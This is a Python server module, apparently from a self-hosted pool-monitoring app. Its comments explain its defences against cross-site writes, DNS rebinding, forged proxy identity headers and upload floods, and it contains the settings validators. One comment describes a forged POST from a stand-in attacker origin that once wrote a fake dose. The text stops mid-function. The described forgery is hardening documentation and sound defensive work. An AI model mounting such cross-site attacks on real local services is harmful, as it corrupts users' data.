#!/usr/bin/env python3
"""A loopback-only server so the Chemicals and Settings tabs can write.

WHY THERE IS A SERVER AT ALL
  The rest of poolhound is generated files. Reading needs no process. But
  logging a dose and changing the pool volume are writes, and the honest choice
  was a form that saves or no form at all — a Save button that quietly discards
  input is worse than a documented command line.

  So this exists, and it is kept as small as the job allows: three POSTs, a
  health check, and static files. No framework, no database, no dependency.

WHY LOOPBACK IS NOT, BY ITSELF, A DEFENCE
  It is tempting to reason that a socket on 127.0.0.1 is unreachable and
  therefore safe. That is true of the network and false of the browser. Any page
  open in any tab can issue requests to 127.0.0.1, and they leave from inside
  this machine — so an unprotected loopback API is writable by every website
  visited while it is running. Proved before it was fixed: a POST carrying
  `Origin: https://evil.example.com` wrote a fabricated dose into the record.

  Three checks close it, and they are layered because each covers what the
  others miss:

  HOST. The Host header must name a loopback address. Without this, an attacker
  who controls a domain can point it at 127.0.0.1 (DNS rebinding) and reach this
  server as a same-origin peer, at which point the origin check has nothing to
  say.

  ORIGIN. A cross-site request that carries an Origin at all must carry one of
  ours. Requests with no Origin — curl, a script, the collectors — are allowed,
  because they were never a browser to begin with.

  TOKEN. Writes require a header carrying a secret minted at startup and handed
  out only by /api/health. A cross-origin page cannot read that response (no
  CORS headers are sent, so the browser withholds the body) and cannot set a
  custom header on a simple form post without a preflight this server refuses.
  This is the check that survives a browser sending no Origin at all.

  The bind address is still not configurable, because the only reason to change
  it would be to expose a write API to the LAN.

  Accept a field it does not recognise. Settings writes touch a fixed list of
  keys in a fixed list of sections; anything else is refused rather than merged.
  A config file is a thing a running system reads, not a scratch pad for
  whatever the browser posts.

WHY IT EDITS config.toml RATHER THAN REWRITING IT
  That file is mostly comments explaining why each value is what it is. There is
  no TOML writer in the standard library, and generating one from a dict would
  throw the comments away — turning a documented file into a bare list of values
  the first time anyone saved from the browser. So a save rewrites the value on
  a matching key line in the right section, in place, and leaves everything else
  exactly as it was.
"""
import collections, csv, datetime as dt, hmac, http.server, json, math, os, posixpath, re, secrets
import socketserver, sys, threading, time, tomllib, traceback, urllib.parse

from . import chemicals as CH
from . import stock as STOCK
from . import config
from . import pool_shape
from . import vault
from . import access
from . import commands as CMD
from .queue_ import QUEUE
from . import locking
from . import audit
from . import aqualink
from . import headers as HDR
from . import switchlog
from . import weather

# The page retries a write once, with a fresh token, when a refusal says this;
# checks_review_integration holds the page's pattern to the wording here.
BAD_TOKEN = "missing or bad token — reload the page"

# Loopback by default, and the only way to change it is to say so explicitly.
#
# In a container "loopback" would mean "reachable by nothing", including the
# reverse proxy, which is a separate container on a bridge network. So the bind
# address is openable — but ONLY to 0.0.0.0 inside a container whose port is
# `expose`d rather than published, which puts it on the docker bridge and
# nowhere else. That is the same exposure as loopback on a single host: the
# packet still has to come through Caddy.
#
# It is an environment variable and not a config key so that it is visible in
# `docker inspect` next to the port list, where the two facts that have to agree
# — "binds 0.0.0.0" and "is not published" — can be read together.
HOST = os.environ.get("POOLHOUND_BIND", "127.0.0.1").strip() or "127.0.0.1"
if HOST not in ("127.0.0.1", "::1", "0.0.0.0"):
    sys.exit(f"POOLHOUND_BIND={HOST!r} refused: loopback or 0.0.0.0 only")
PORT = int(os.environ.get("POOLHOUND_PORT", "8787"))

# Minted per process. Not persisted: a token that outlives the process would
# have to be stored somewhere, and there is nothing here worth the risk of
# leaving a credential on disk.
TOKEN = secrets.token_urlsafe(32)
TOKEN_HEADER = "X-Poolhound-Token"

ALLOWED_HOSTS = {f"127.0.0.1:{PORT}", f"localhost:{PORT}", f"[::1]:{PORT}",
                 "127.0.0.1", "localhost"}
ALLOWED_ORIGINS = {f"http://127.0.0.1:{PORT}", f"http://localhost:{PORT}",
                   f"http://[::1]:{PORT}"}

# On the server the process still binds loopback; a reverse proxy in front terminates
# TLS and enforces Entra. Adding the public name here lets the Host and Origin
# checks keep working through that proxy without ever binding publicly — the
# rule that this never listens on a routable address is not relaxed, only the
# names it will answer to.
# Comma-separated, because the site answers to more than one name: an alias that
# is not listed here fails the Host check and every write from it is refused,
# which presents as "the site works but nothing saves" — a confusing way to
# discover a missing entry.
PUBLIC_HOSTS = [h.strip() for h in
                os.environ.get("POOLHOUND_PUBLIC_HOST", "").split(",") if h.strip()]
PUBLIC_HOST = PUBLIC_HOSTS[0] if PUBLIC_HOSTS else ""
for _h in PUBLIC_HOSTS:
    ALLOWED_HOSTS |= {_h, f"{_h}:443", f"{_h}:80"}
    ALLOWED_ORIGINS |= {f"https://{_h}", f"http://{_h}"}

# Headers a reverse proxy sets once it has authenticated somebody. Read in this
# order; the first that is present wins.
#
# WHAT ACTUALLY MAKES THESE TRUSTWORTHY, stated plainly because the old sentence
# here ("nothing reaches this process except through that proxy — which is
# exactly why the bind address stays on loopback") stopped describing the
# deployment and nobody noticed. On the server this process binds 0.0.0.0 inside a
# container on a shared docker bridge, merged into the server's compose file. The
# port is `expose`d and never published, so nothing off the host reaches it —
# but every OTHER container on that bridge can open poolhound:8787 directly, and
# the `request_header -X-Forwarded-Email` lines that delete a client-supplied
# identity live on the poolhound.example.com vhost in Caddy, which a sibling
# container does not go through.
#
# So the honest statement is: these headers are trusted because of DOCKER
# NETWORK MEMBERSHIP plus Caddy stripping them on the one path from outside.
# Anything that can already open a socket to this container can claim to be
# anybody. That is a smaller blast radius than it sounds — it needs code
# execution in a sibling container on the same host — but it is not the same
# claim as "loopback", and writing the weaker claim down is the only way the
# next person can decide whether it is still good enough.
# ORDER IS PRECEDENCE: whoami() takes the first of these that has a value, so
# the email-shaped headers come first and the username is the fallback.
#
# X-Auth-Request-User WAS COPIED BY THE PROXY AND READ BY NOBODY. The Caddy
# vhost strips it on the way in (so the client cannot forge it) and then
# re-adds it from oauth2-proxy in both forward_auth blocks -- and it was not in
# this tuple, so it crossed the wire on every authenticated request and was
# dropped on the floor. Harmless here, because X-Auth-Request-Email is copied
# alongside it and is read; not harmless for the installs the README invites,
# since GitHub and some Authelia configurations issue no email claim at all and
# the only identity on offer is the username. Those installs saw "anonymous"
# with every header present.
#
# Last in the list, so nothing changes for an install that has an email.
# PROVING THE REQUEST CAME THROUGH THE PROXY, rather than inferring it from
# network position.
#
# The paragraph above states the weakness honestly and then leaves it standing:
# identity is trusted because of docker network membership, and every sibling
# container on that bridge can open poolhound:8787 and claim to be anybody.
# Measured on the author's stack: eleven siblings, and neither compose file
# declares a `networks:` key, so they all share the default one.
#
# A shared secret turns "you are on the right network" into "you hold the thing
# only Caddy holds". Caddy sets this header AFTER the strip block (so a client
# cannot supply it) and poolhound compares it before reading any identity.
#
# OPT-IN, AND FOR THE SAME REASON access.py's policy is: an upgrade that
# started refusing every header would lock the owner out of their own pool.
# Unset, behaviour is exactly what it was and /api/health reports the boundary
# as unproven so the gap is visible rather than assumed closed. Set it, and a
# sibling container gets 'anonymous'.
PROXY_AUTH_HEADER = "X-Poolhound-Proxy-Auth"
PROXY_SECRET = os.environ.get("POOLHOUND_PROXY_SECRET", "").strip()
# TUNNEL MODE ONLY (deploy/compose.tunnel.yml sets it). Every request then
# reaches Caddy from the one cloudflared container, so the right-most
# forwarded address -- what client_key() reads -- is the tunnel, for everyone,
# and the per-client limits become one shared bucket. Caddy there trusts the
# pinned tunnel subnet alone, takes the visitor from CF-Connecting-IP and
# forwards "<visitor>, <cloudflared>"; from any other peer it forwards one
# entry, the peer. So the visitor is the left of EXACTLY two, and only then.
TUNNEL_CLIENT_HOP = os.environ.get("POOLHOUND_TUNNEL_CLIENT_HOP", "").strip() == "1"

IDENTITY_HEADERS = ("X-MS-CLIENT-PRINCIPAL-NAME",   # Azure App Service Easy Auth
                    "X-Forwarded-Email",            # oauth2-proxy
                    "X-Forwarded-User",
                    "X-Auth-Request-Email",
                    "X-Auth-Request-User")          # no email claim (GitHub, some Authelia)

# THE PROVIDER'S ROLES, as oauth2-proxy passes them with --set-xauthrequest and
# --oidc-groups-claim=roles. Read by roles() under the same trust as the
# identity above, and stripped from every client by the vhost. access.py maps
# them to levels; see "provider roles" there.
GROUPS_HEADER = "X-Auth-Request-Groups"

# AGENT_TOKEN_FILE USED TO BE DECLARED HERE, and the lookup with it — see
# vault.TOKEN_FILE. It was an absolute path POOLHOUND_VAULT does not move,
# consulted BEFORE vault.agent_token(), so it was a route to the household's
# shared secret that sat outside the isolation boundary while every assertion
# about that boundary passed. One function owns every route to the token now.

# Routes that anybody may POST to, signed in or not.
#
# The volume calculator is useful to any pool owner and knows nothing about this
# one: it takes an outline and returns a number. Both of these are PURE — they
# read nothing, write nothing and remember nothing, so there is no state for an
# anonymous caller to reach. /api/pool-shape (no suffix) is deliberately NOT
# here: that one saves the answer as this pool's volume, which is a write and
# stays behind the gate.
#
# They still cost CPU and bandwidth — a photo upload and an image decode — so
# they carry their own tighter rate limit rather than sharing the write budget.
PUBLIC_POST = {"/api/pool-shape/compute", "/api/photo"}

# How many uploaded photos may be DECODING at once. Few, because each one holds
# its bytes plus a decoded bitmap, and the container has 512 MB for everything.
# The public rate limit below bounds requests per minute and bounds nothing
# about concurrency: it would happily admit thirty simultaneous decodes.
#
# TWO LIMITS, BECAUSE READING AND DECODING ARE DIFFERENT COSTS. The decode slot
# is taken only once the body is complete: taken before the read, two slow
# uploads held both slots for the whole read deadline and the tracer was down
# for everybody. The READ has its own bound -- a few uploads at once, a total
# byte budget, and a minimum rate -- so the allocations in flight are bounded
# without a slow client holding the thing that decodes. The bytes stay
# reserved until the request is answered, because the buffer lives through
# the decode.
#
# ONE DECODE AT A TIME, AND ONE PHOTO'S BYTES IN FLIGHT, since the decode was
# measured: a 24 Mpx HEIC -- a newer iPhone's default -- peaks near 310 MB in
# its child. mem_limit has to hold this process, the bytes being read, the
# copy the child stages in /tmp (a tmpfs, so it is memory too) and one
# decode; t_the_photo_path_fits_in_the_containers_memory adds them up and
# holds the sum under compose's mem_limit. It did not fit with two decodes, a 60 MB cap and
# a 150 MB read budget, which is how one upload could take the server down.
# And the decode runs in a child (pool_shape.prepare_photo_bounded), so a
# decode that outgrows its budget anyway is the child the kernel kills, not
# this process.
PHOTO_SLOTS = 1
_PHOTO_SLOTS = threading.Semaphore(PHOTO_SLOTS)
PHOTO_MAX_BYTES = pool_shape.MAX_PHOTO_BYTES
_UPLOADS = threading.Semaphore(3)
UPLOAD_BUDGET = PHOTO_MAX_BYTES
_upload_bytes = [0]
_upload_lock = threading.Lock()
# A body that has not arrived by now is not coming. Per-recv timeouts alone let a
# client drip one byte every 29 seconds and hold an upload for ever.
PHOTO_READ_DEADLINE_S = 120
# ...and once the first few seconds are past, one arriving slower than this is
# a drip, not a phone on a bad connection, and is dropped.
UPLOAD_MIN_RATE, UPLOAD_GRACE_S = 64 * 1024, 5.0


def reserve_upload(n):
    """Take `n` bytes of the upload budget, or say there is no room."""
    with _upload_lock:
        if _upload_bytes[0] + n > UPLOAD_BUDGET:
            return False
        _upload_bytes[0] += n
        return True


def release_upload(n):
    with _upload_lock:
        _upload_bytes[0] = max(0, _upload_bytes[0] - n)

# PER CLIENT, NOT PER PROCESS. One global bucket of 30 meant one noisy caller
# took the calculator away from everybody else on the internet, and one stuck
# tab took the write budget away from the household. Each bucket is keyed now:
# the public one by client address (client_key()), the write one by identity.
# The global ceiling stays, higher, because the per-client one is defeated by
# anyone with more than one address and the CPU behind it is shared.
PUBLIC_RATE, PUBLIC_WINDOW_S = 30, 60
PUBLIC_RATE_ALL = 300
# How many distinct clients the buckets remember. A flood of fresh addresses
# must not be a memory leak; the oldest-touched bucket is forgotten first.
_BUCKETS_MAX = 4096
_public_hits = collections.deque()
_public_by = collections.OrderedDict()

# Both limiters read a deque, decide, and then append. In a threaded server that
# gap lets roughly one extra request per concurrent thread through -- not
# exploitable into anything worse, since the buckets are small and the work
# behind them is bounded, but a limit that is documented as 30 and is actually
# "30 plus however many threads happen to be in here" is a limit that does not
# mean what it says. One lock covers both; they are microseconds apart.
_rate_lock = threading.Lock()


def _bucket_ok(buckets, key, limit, window, now):
    """One keyed sliding window. Called under _rate_lock."""
    q = buckets.get(key)
    if q is None:
        q = buckets[key] = collections.deque()
        while len(buckets) > _BUCKETS_MAX:
            buckets.popitem(last=False)
    buckets.move_to_end(key)
    while q and now - q[0] > window:
        q.popleft()
    if len(q) >= limit:
        return False
    q.append(now)
    return True


def public_rate_ok(client="-"):
    with _rate_lock:
        now = time.time()
        while _public_hits and now - _public_hits[0] > PUBLIC_WINDOW_S:
            _public_hits.popleft()
        if len(_public_hits) >= PUBLIC_RATE_ALL:
            return False
        if not _bucket_ok(_public_by, client, PUBLIC_RATE, PUBLIC_WINDOW_S, now):
            return False
        _public_hits.append(now)
        return True


def same_secret(presented, want):
    """Constant-time equality that cannot raise.

    hmac.compare_digest refuses a str holding anything outside ASCII with a
    TypeError, and every value compared here arrives in a header the CLIENT
    chose. So a token, a Bearer or a proxy secret carrying one non-ASCII
    character used to take the request down with a traceback instead of
    refusing it. Bytes on both sides, and anything that still fails is "no".
    """
    try:
        return hmac.compare_digest(
            str(presented or "").encode("utf-8", "surrogatepass"),
            str(want or "").encode("utf-8", "surrogatepass")) and bool(want)
    except Exception:                                     # noqa: BLE001
        return False


# The last reason the token could not be looked up, for the operator. Not a
# cache of the token and never the token itself: a bare 403 on the agent routes
# is indistinguishable from "the Pi is unplugged", and the reason lives in the
# one place nobody watching the page can see — the server's stderr.
_agent_token_error = [None]

# WHEN THE AGENT LAST AUTHENTICATED WITH THE OUTGOING TOKEN. 0.0 means it is on
# the current one. A rotation is a sequence of steps a person takes across two
# machines, and the step people do not do is the last one — so the state "the
# server has a new token and the Pi is still presenting the old" is reported by
# /api/health rather than left to be remembered. Process-local on purpose: it
# is a claim about the connection this process is serving.
_on_previous_token = [0.0]

def agent_token():
    """The shared secret the Pi presents, or None.

    Every route to it — file, then Key Vault — is inside
    vault.agent_token() now, in that order, so the isolation guard covers
    both. This layer exists only to turn "could not ask" into something a
    person can read, rather than the silence it used to be: the `except
    Exception: return None` here was what let a Key Vault outage read as an
    unconfigured server, close every agent route and take the Pi off the air
    with nothing anywhere saying why.
    """
    try:
        tok = vault.agent_token(create=False)
    except vault.VaultError as e:
        if _agent_token_error[0] != str(e):
            print(f"server: the agent token could not be looked up: {e}",
                  file=sys.stderr, flush=True)
        _agent_token_error[0] = str(e)
        return None
    _agent_token_error[0] = None
    return tok

# Writes are cheap but not free — each one re-renders the page. A stuck client
# retrying in a loop should be slowed down rather than allowed to spin the CPU.
HEARTBEAT_S = 20
# DETECTION COSTS TWO HEARTBEATS, NOT ONE, and the interval is set from that.
#
# A socket whose peer has gone accepts the first write into the kernel buffer
# and raises only once the RST has come back — which is after the next write.
# So a dead agent is noticed on the SECOND heartbeat, and at 45 seconds that
# measured 90 seconds exactly. For all of it /api/health reported the Pi
# connected and /api/control accepted commands, painting them amber and waiting
# for a queue nobody was draining.
#
# Writing the heartbeat twice in one cycle does NOT help: both land in the
# buffer before the reset arrives. Only separation in time does. 20 seconds
# gives a worst case near 40, costs seven bytes a cycle, and is what the
# docstring below can honestly call "seconds".

RATE_LIMIT, RATE_WINDOW = 40, 60.0
# Keyed by identity: one person's stuck tab spends that person's budget.
_writes = collections.OrderedDict()

def rate_ok(who="-"):
    with _rate_lock:
        return _bucket_ok(_writes, who, RATE_LIMIT, RATE_WINDOW, time.monotonic())


def exempt_from_write_limit(route, data):
    """An OFF is never held back by the write budget.

    The budget exists to slow a client spinning in a loop, and the cost of
    slowing one is a few seconds. The cost of refusing "heater off" because
    somebody else -- or the same person's other tab -- spent the minute's
    budget is a gas heater left running. commands.is_off() is the one
    statement of what counts as an off; the queue and the Pi still apply their
    own command ceilings, which are the checks that protect the panel.
    """
    # A scene's Stop is nothing but offs (scenes.stop_steps), so it is one too.
    return (route == "/api/control" and isinstance(data, dict)
            and (CMD.is_off(data) or data.get("action") == "scene_stop"))

def _s(v):
    """Whatever arrived, as text. JSON is not a form.

    `(data.get("chemical") or "").strip()` reads as careful and is not: it
    handles None and handles nothing else, because JSON carries numbers,
    booleans, lists and objects where a form carries only strings. A body of
    {"chemical": 5} reached `.strip()` on an int and raised AttributeError out
    of the handler — measured across a sweep of type-confusion probes, 11 of 14
    closed the connection with no HTTP status at all.

    So every untrusted field is read through this, and a wrong TYPE becomes the
    ordinary wrong-VALUE refusal the route already knows how to give: 5 becomes
    "5" and comes back as "unknown chemical '5'", which is both true and
    actionable. Lists and objects stringify into something no validator accepts,
    which is the correct outcome for them too.
    """
    return "" if v is None else str(v)

def _num(v):
    """A JSON number, or None. `true` is not 1 here.

    The sibling of _s() and the same argument: float(True) is 1.0, so a body
    carrying a boolean where an amount belongs logged one fluid ounce of acid
    rather than being refused. A measurement or a dose is a number somebody
    wrote down; a boolean never was one.
    """
    if v is None or isinstance(v, bool):
        return None
    try:
        return float(v)
    except (TypeError, ValueError):
        return None

def _bool(v):
    """Checkboxes arrive as true/false, "true"/"false", or "on"/absent."""
    if isinstance(v, bool):
        return v
    return str(v).strip().lower() in ("1", "true", "yes", "on")

def _addr(v, allow_blank=False):
    v = (v or "").strip()
    if not v:
        return "" if allow_blank else None
    # Not a full RFC check — just enough that a typo does not become a config
    # value that fails silently at the moment an alarm needs to go out.
    return v if re.fullmatch(r"[^@\s]{1,64}@[A-Za-z0-9._-]{1,253}\.[A-Za-z]{2,24}", v) else None

def _addrs(v):
    """One or more addresses, comma- or space-separated.

    Every address must be valid or the whole field is rejected. Dropping the bad
    one and keeping the rest would be friendlier right up to the moment an alarm
    goes to two people instead of three and nobody knows why — a typo in a
    notification list has to be visible at the moment it is typed, because its
    consequence only shows up when something has already gone wrong.
    """
    v = (v or "").strip()
    if not v:
        return ""
    parts = [p for p in re.split(r"[,;\s]+", v) if p]
    out, seen = [], set()
    for p in parts:
        if not _addr(p):
            return None
        if p.lower() not in seen:
            seen.add(p.lower()); out.append(p)
    return ", ".join(out)

# Every key a save is allowed to touch: (section, key, coercion).
def _cadence_hours(tool, v):
    """An interval in hours, refused outside the bounds its source declares.

    REFUSED, NOT CLAMPED. volume_gallons was clamped once -- max(100, ...) --
    so a typed 0 was written as 100 and reported as saved, which is a save that
    returns a different number from the one submitted. A cadence is the same
    shape of value: somebody would set "every hour", be told it saved, and
    believe the product was doing it.
    """
    from . import cadence
    src = cadence.SOURCES.get(tool)
    if src is None:
        return None
    try:
        n = int(float(v))
    except (TypeError, ValueError):
        return None
    return n if src["floor_hours"] <= n <= cadence.CEILING_HOURS else None


def _cadence_hour(v):
    """An hour of the day, 0-23, in UTC. Blank clears it back to the default."""
    if str(v).strip() == "":
        return CLEAR
    try:
        n = int(float(v))
    except (TypeError, ValueError):
        return None
    return n if 0 <= n <= 23 else None


def record_panel_change(body, cfg):
    """One audit row for a panel change the agent SAW, rather than issued.

    WHY THIS ROUTE EXISTS. poolhound's audit log recorded only what poolhound
    itself did, and there are six doors to that panel -- AqualinkD's UI, the
    optional poolhound local page on the Pi, aquapda_sim, aqmanager, the wall remote, the keypad
    and the panel's own schedules. So on 2026-09-30 the pump ran a second block
    from 21:00 past midnight, free chlorine rose a full point, and the one
    place that should have explained it was empty.

    THE DOOR IS A CLAIM AND THE CHANGE IS NOT. The change was observed on the
    panel, which is the authority. The door comes from an unauthenticated page
    on the house LAN, so it is allowlisted in commands.DOORS and written as
    `door:<name>` -- never as an identity, because a name nothing verified in an
    append-only log is worse than no name at all.
    """
    changed = body.get("changed")
    if not isinstance(changed, list):
        return None, "changed must be a list of column names"
    # AGAINST THE COLUMNS THAT EXIST, so a caller cannot write arbitrary text
    # into a permanent record. Same shape as the ack that accepted any id and
    # wrote it to audit.csv forever.
    cols = [c for c in changed if isinstance(c, str) and c in aqualink.COLS]
    if not cols:
        return None, "no recognised column in `changed`"
    door = CMD.door_label(body.get("door")) if body.get("door") else None
    audit.record("panel.change", ",".join(sorted(cols)),
                 detail=("seen on the panel"
                         + (f", claimed by {door}" if door else
                            " — no door said it was theirs")),
                 by=door or "panel", cfg=cfg)
    return {"recorded": sorted(cols), "door": door or ""}, None


SETTABLE = {
    # Refused outside the range, not clamped into it. max(100.0, float(v)) meant
    # a typed 0 or a pasted -5000 was WRITTEN AS 100 and reported as saved: the
    # save returned a different number from the one submitted, for the single
    # value every dose figure multiplies through. Every other numeric key in
    # this table already refuses; this one rewrote the owner's input.
    # And blank clears it — "I do not know" has to be expressible for the value
    # whose whole docstring argues that not-set is a state.
    "volume_gallons":   ("pool", "volume_gallons", lambda v: _bounded(v, 100, 500000)),
    "volume_estimated": ("pool", "volume_estimated", lambda v: bool(v) and v != "false"),
    "sanitiser":        ("pool", "sanitiser",
                         lambda v: v if v in ("salt_cell", "liquid", "tablet") else None),
    "acid_pct":         ("pool", "acid_pct", lambda v: float(v) if 0 < float(v) <= 100 else None),
    "spa_shares_water": ("pool", "spa_shares_water", _bool),
    # The pump's RATED draw, off its label -- not a measurement. Blank clears it,
    # because "I do not know" has to be expressible: the alternative is that a
    # number typed once can never be withdrawn and every later energy figure
    # rests on it.
    # The assistant's endpoint. The KEY is not here and must never be: it goes
    # through /api/credential into the vault, like every other secret. These
    # two are an address and a model name, which are settings and not secrets.
    # THE ASSISTANT'S ENDPOINT IS WHERE THIS POOL'S READINGS AND THE API KEY
    # BOTH GO, so it is the one setting whose shape is worth insisting on. An
    # arbitrary endpoint is deliberate — "a model on your own network is a
    # base_url change and nothing leaves at all" — but an arbitrary STRING is
    # not the same freedom: it was accepting anything that survived .strip(),
    # including text with no scheme and nothing resembling a host.
    # And plain http only to this machine or the local network: see
    # assistant.endpoint_problem, which ask() applies again on every call.
    "ai_base_url":      ("ai", "base_url", lambda v: _ai_url(v)),
    "ai_model":         ("ai", "model", lambda v: _token(v, 128)),
    # The pool's AVERAGE depth, for when no shape has been traced: it is what
    # turns a drain's inches into the share of water replaced. A traced shape
    # wins over it (render.py), because a trace measured what this guesses.
    "average_depth_ft": ("pool", "average_depth_ft",
                         lambda v: CLEAR if str(v).strip() == "" else
                         (float(v) if 1 <= float(v) <= 15 else None)),
    "pump_watts":       ("pool", "pump_watts",
                         lambda v: CLEAR if str(v).strip() == "" else
                         (float(v) if 0 < float(v) <= 10000 else None)),
    # WHERE THE POOL IS, as a person knows it. Stored as typed, and turned into
    # the [weather] latitude and longitude by save_settings(), which asks the
    # weather source's own geocoder -- see weather.geocode() for what is sent
    # and what is kept. Blank clears the code and leaves the coordinates alone:
    # withdrawing the convenience is not the same request as stopping weather.
    "weather_postal":   ("weather", "postal_code",
                         lambda v: CLEAR if str(v).strip() == "" else
                         (str(v).strip().upper()
                          if weather.POSTAL_RE.match(str(v).strip()) else None)),
    "weather_country":  ("weather", "country",
                         lambda v: (str(v).strip().upper() or "US")
                         if weather.COUNTRY_RE.match(str(v).strip().upper() or "US")
                         else None),
    # Whether bin/updates asks GitHub for the newest release. Only a switch:
    # the repository it asks about is written by deploy/install.sh from the
    # checkout's origin, never through this endpoint, because a page that could
    # set it could point the daily request anywhere.
    "updates_check":    ("updates", "check", _bool),
    "kwh_cost":         ("power", "kwh_cost",
                         lambda v: CLEAR if str(v).strip() == "" else
                         (float(v) if 0 < float(v) < 100 else None)),
    # What this household pays per gallon or pound, for the upkeep table's cost
    # column. Blank clears, and a cleared price falls back to the labelled
    # retail reference rather than to nothing -- the page says which it used.
    # The setting names are config.PRICE_SETTINGS's, so the reader and this
    # writer cannot spell them differently.
    **{name: ("prices", name,
              lambda v: CLEAR if str(v).strip() == "" else
              (float(v) if 0 < float(v) < 1000 else None))
       for name in config.PRICE_SETTINGS.values()},
    # BLANK CLEARS THESE. "This host does not poll the controller, the Pi pushes
    # to it" is the true statement on the server, and the only way to say it is to
    # empty the box -- which was refused as "invalid: aqualink_host" and, because
    # a save is all-or-nothing and the browser posts the whole form, took four
    # unrelated legitimate edits down with it.

    # HOW OFTEN EACH LAB IS PULLED. The only setting in this table that spends
    # somebody else's quota, so it is the only one whose bound is a promise
    # rather than a sanity check: WaterGuru asks for no more than two calls a
    # day, and twelve hours is the shortest interval that honours the second.
    #
    # REFUSED HERE AND CLAMPED THERE, on purpose. This is the writing path and
    # it says no; cadence.every_hours() is the reading path and it clamps,
    # because a config.toml edited by hand on the share never came through this
    # endpoint at all. The floor lives in cadence.SOURCES either way -- one
    # number, read by both, rather than a dropdown that agrees with a validator
    # until somebody edits one of them.
    "wg_every_hours":  ("collection", "waterguru_every_hours",
                        lambda v: _cadence_hours("wg-collect", v)),
    "wg_hour_utc":     ("collection", "waterguru_hour_utc", _cadence_hour),
    "le_every_hours":  ("collection", "leslies_every_hours",
                        lambda v: _cadence_hours("leslies", v)),
    "le_hour_utc":     ("collection", "leslies_hour_utc", _cadence_hour),

    # Notifications. Every one of these is a switch or an address; the SMTP
    # password is deliberately absent, because it lives in its own file and this
    # endpoint has no business accepting one.
    "n_email":       ("notify", "email",      _bool),
    "n_collectors":  ("notify", "collectors", _bool),
    "n_chemistry":   ("notify", "chemistry",  _bool),
    "n_daily":       ("notify", "daily",      _bool),
    "n_anomalies":   ("notify", "anomalies",  _bool),
    "n_schedules":   ("notify", "schedules",  _bool),
    "n_filter":      ("notify", "filter",     _bool),
    "n_stock":       ("notify", "stock",      _bool),
    "n_pool_heat":   ("notify", "pool_heat",  _bool),
    "n_spa_heat":    ("notify", "spa_heat",   _bool),
    "n_spa":         ("notify", "spa",        _bool),
    "n_freeze":      ("notify", "freeze",     _bool),
    "n_email_to":    ("notify", "email_to",   _addrs),
    "n_email_from":  ("notify", "email_from", lambda v: _addr(v, allow_blank=True)),
    # Blank clears, for the same reason: email is off by default, and an install
    # that has turned it off again has to be able to say so.
    "n_smtp_host":   ("notify", "smtp_host",  lambda v: _host(v)),
    "n_smtp_port":   ("notify", "smtp_port",  lambda v: _port(v)),
    "n_smtp_tls":    ("notify", "smtp_tls",   _bool),
    "n_smtp_credentials": ("notify", "smtp_credentials",
                           lambda v: CLEAR if str(v or "").strip() == "" else
                           (v if re.fullmatch(r"[~/][\w./~-]{0,255}", v) else None)),
    "n_email_min_severity": ("notify", "email_min_severity",
                             lambda v: v if v in ("info", "serious", "critical") else None),
    # How long anything may run -- a scene, a light, the spa -- before it is
    # an alert. anomaly.RULES["left_on"]; blank goes back to its default, 0
    # stops it. A column set in [anomaly.left_on] by hand still overrides it.
    "n_running_hours": ("anomaly.left_on", "hours", lambda v: _running_hours(v)),
}


def _running_hours(v):
    """0 (off), or 1 to 72 hours; CLEAR for blank; None meaning refuse."""
    got = _bounded(v, 0, 72)
    return got if got in (CLEAR, 0.0) or (got or 0) >= 1 else None

def _host(v):
    """A hostname or IP, CLEAR for blank, None meaning refuse."""
    s = str(v or "").strip()
    if s == "":
        return CLEAR
    return s if re.fullmatch(r"[A-Za-z0-9._-]{1,253}", s) else None


def _port(v):
    """A TCP port, CLEAR for blank, None meaning refuse."""
    s = str(v or "").strip()
    if s == "":
        return CLEAR
    try:
        n = int(s)
    except ValueError:
        return None
    return n if 1 <= n <= 65535 else None


# WHAT WOULD HAVE BEEN ACCEPTED, in the voice the reading form already uses.
#
# Every Settings refusal was the literal string "invalid: " plus the field name.
# Two forms on the same tab held opposite standards: Record-a-reading refuses
# with "ta of 730 is outside 0-400, which is not a reading a pool test produces
# — check the decimal point", and Settings said "invalid: n_smtp_port" and
# stopped. The owner was told a field was wrong and nothing about what would be
# right — and because a save is all-or-nothing, the rest of their edits went
# with it, so they could not even find the offending one by elimination.
WHY = {
    "volume_gallons": "the pool volume must be between 100 and 500,000 gallons "
                      "(leave it empty if you do not know it)",
    "sanitiser": "the sanitiser must be one of salt_cell, liquid or tablet, and "
                 "cannot be left empty — the targets depend on it",
    "acid_pct": "the acid strength must be a percentage above 0 and at most 100 "
                "(muriatic ships at 31.45 and at 14.5), and cannot be left empty "
                "— every dose figure is computed through it",
    "pump_watts": "the pump's rated draw must be between 1 and 10,000 watts "
                  "(leave it empty if you do not know it)",
    "average_depth_ft": "the average depth must be between 1 and 15 feet "
                        "(leave it empty if a shape is traced or you do not know)",
    "weather_postal": "the postal code is 2 to 10 letters, digits, spaces or "
                      "hyphens (leave it empty to keep the location as it is)",
    "weather_country": "the country is a two-letter code, such as US",
    "kwh_cost": "the electricity price must be above 0 and under 100 per kWh "
                "(leave it empty if you do not know it)",
    **{name: "a chemical price must be above 0 and under 1,000 per gallon or "
             "pound (leave it empty to use the typical retail price)"
       for name in config.PRICE_SETTINGS.values()},
    "n_email_to": "every address in the alert list must be a real address — one "
                  "typo is refused rather than silently dropped, because an "
                  "alarm going to two people instead of three shows up only "
                  "once something has already gone wrong",
    # "leave it empty" was only true WITH a stored credential. Without one there
    # is no username to borrow and the old code invented a From on this author's
    # domain; it now refuses, so the help has to say when the field is required.
    "n_email_from": "that is not an email address (it may be left empty only "
                    "when a sign-in is stored, whose username is then used)",
    "n_smtp_host": "the SMTP server must be a hostname or IP address "
                   "(leave it empty to switch outgoing mail off)",
    "n_smtp_port": "the SMTP port must be between 1 and 65535 "
                   "(leave it empty to switch outgoing mail off)",
    "n_smtp_credentials": "that must be a path beginning with ~ or / "
                          "(leave it empty to use the vault instead)",
    "n_email_min_severity": "the alert threshold must be info, serious or critical",
    "ai_base_url": "the assistant's endpoint must be an https URL, or plain http "
                   "only to this machine or the local network — the API key "
                   "goes with every question",
}


def _bounded(v, lo, hi):
    """A number inside [lo, hi], CLEAR for blank, or None meaning refuse."""
    s = str(v).strip()
    if s == "":
        return CLEAR
    f = float(s)                      # ValueError here is caught by save_settings
    if not math.isfinite(f) or not (lo <= f <= hi):
        return None
    return f


# A sentinel for "this key was not present", because None IS a value a config
# can legitimately hold and `dict.get(k)` cannot tell the two apart.
def _url(v):
    """An http(s) URL, or None — which save_settings reads as invalid.

    Blank is allowed and clears the setting; the assistant then reports itself
    unconfigured, which is the honest state of an install that has not chosen
    a provider.
    """
